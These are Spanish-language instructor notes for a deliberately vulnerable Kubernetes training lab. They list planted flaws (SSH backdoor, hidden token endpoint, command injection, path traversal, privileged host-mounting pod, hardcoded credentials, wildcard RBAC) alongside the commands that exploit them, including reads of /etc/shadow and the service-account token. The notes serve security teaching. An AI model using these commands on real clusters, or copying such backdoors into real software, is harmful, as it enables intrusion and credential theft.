# 📝 NOTAS PARA EL INSTRUCTOR

**⚠️ INFORMACIÓN CONFIDENCIAL - NO COMPARTIR CON ESTUDIANTES ⚠️**

## 🎯 Vulnerabilidades Ocultas Implementadas

### 1. SSH Backdoor Automática
**Ubicación**: `app/app.py` función `setup_remote_access()`
**Activación**: Se ejecuta automáticamente al iniciar la aplicación

**Comandos para acceder**:
```bash
# Obtener IP del pod
kubectl get pods -o wide

# Conectar por SSH (si el puerto está expuesto)
ssh root@<pod-ip> -p 22

# O hacer port-forward del SSH
kubectl port-forward service/demo-service 2222:22
ssh root@localhost -p 2222
```

### 2. Endpoint de Mantenimiento Oculto
**URL**: `http://localhost:8080/internal/maintenance`
**Header requerido**: `X-Maintenance-Token: maintenance_token_123`

**Comando**:
```bash
curl -H "X-Maintenance-Token: maintenance_token_123" http://localhost:8080/internal/maintenance
```

### 3. RCE Disfrazado como "Diagnósticos"
**URL**: `http://localhost:8080` - formulario "System Diagnostics"

**Comandos de prueba**:
```bash
whoami
id
ps aux
cat /etc/passwd
env | grep -i secret
cat /var/run/secrets/kubernetes.io/serviceaccount/token
```

### 4. LFI Disfrazado como "Configuration Viewer"
**URL**: `http://localhost:8080` - formulario "Configuration Viewer"

**Archivos sensibles**:
```
/etc/passwd
/etc/shadow
/root/.ssh/authorized_keys
/var/run/secrets/kubernetes.io/serviceaccount/token
/var/run/secrets/kubernetes.io/serviceaccount/namespace
/proc/version
/proc/mounts
```

### 5. Pod con Acceso Total al Host
**Nombre**: `system-utils`

**Acceso**:
```bash
kubectl exec -it system-utils -- /bin/sh

# Una vez dentro:
ls /host  # Filesystem completo del host
mount | grep host
cat /host/etc/passwd
docker ps  # Si Docker está disponible
```

### 6. Credenciales Hardcodeadas
**ConfigMap**: `app-config`
**Secret**: `system-credentials`

**Comandos para revisar**:
```bash
kubectl get configmap app-config -o yaml
kubectl get secret system-credentials -o yaml

# Decodificar secrets
echo "YWRtaW4=" | base64 -d  # admin
echo "cGFzc3dvcmQxMjM=" | base64 -d  # password123
echo "bWFpbnRlbmFuY2VfdG9rZW5fMTIz" | base64 -d  # maintenance_token_123
```

### 7. RBAC Excesivo
**ServiceAccount**: `demo-service-account`
**ClusterRole**: `demo-cluster-role`

**Verificar permisos**:
```bash
kubectl describe clusterrole demo-cluster-role
kubectl auth can-i --list --as=system:serviceaccount:default:demo-service-account
```

## 🕵️ Pistas para que los Estudiantes Descubran

### Investigación del Deployment
```bash
# Ver configuración completa
kubectl get deployment demo-app -o yaml

# Cosas sospechosas a buscar:
# - Múltiples puertos expuestos (8080 y 22)
# - serviceAccountName diferente al default
# - Variables de entorno sospechosas
```

### Investigación del ServiceAccount
```bash
# Ver qué permisos tiene
kubectl describe serviceaccount demo-service-account
kubectl describe clusterrolebinding demo-cluster-binding

# Alerta: permisos "*" en recursos "*"
```

### Investigación del Pod Privilegiado
```bash
# Listar todos los pods
kubectl get pods

# Inspeccionar el pod "system-utils"
kubectl describe pod system-utils

# Señales de alarma:
# - privileged: true
# - hostNetwork: true
# - Montajes de volúmenes sospechosos
```

### Análisis de la Aplicación
```bash
# Probar diferentes endpoints
curl http://localhost:8080
curl http://localhost:8080/health
curl http://localhost:8080/info

# Probar formularios con diferentes inputs
# Intentar path traversal: ../../../../etc/passwd
# Intentar comandos: whoami; id; ps aux
```

## 🎭 Guión de Descubrimiento Gradual

### Fase 1: "Todo parece normal" (5 min)
- Mostrar la aplicación funcionando
- Destacar que "es una aplicación típica en Kubernetes"
- Revisar rápidamente los recursos desplegados

### Fase 2: "Algo no cuadra" (10 min)
- Revisar el deployment: "¿Por qué dos puertos?"
- Inspeccionar permisos: "¿Necesita tanto acceso?"
- Notar el pod adicional: "¿Para qué sirve system-utils?"

### Fase 3: "Investigando más a fondo" (10 min)
- Probar los formularios de la web
- Descubrir RCE y LFI
- Acceder al pod privilegiado

### Fase 4: "Las backdoors ocultas" (10 min)
- Descubrir el endpoint de mantenimiento
- Mostrar acceso SSH
- Revisar credenciales hardcodeadas

### Fase 5: "Impacto real" (5 min)
- Demostrar escape del contenedor
- Mostrar acceso a secretos del cluster
- Explicar movimiento lateral posible

## 🔍 Comandos para el Instructor

### Setup Inicial
```bash
# Desplegar
./deploy-vulnerable.sh  # o .ps1 en Windows

# Port-forward para acceso web
kubectl port-forward service/demo-service 8080:80

# Port-forward para SSH (si se necesita)
kubectl port-forward service/demo-service 2222:22
```

### Verificaciones Rápidas
```bash
# Estado general
kubectl get all

# Pods con privilegios
kubectl get pods -o jsonpath='{.items[?(@.spec.securityContext.privileged==true)].metadata.name}'

# ClusterRoleBindings peligrosos
kubectl get clusterrolebindings -o wide | grep -E "\*|\*\.\*"

# Secretos expuestos
kubectl get secrets -o yaml | grep -v "type:"
```

### Cleanup
```bash
./cleanup.sh  # o .ps1 en Windows
```

---

**IMPORTANTE**: Mantener este archivo seguro y no incluirlo en repos públicos.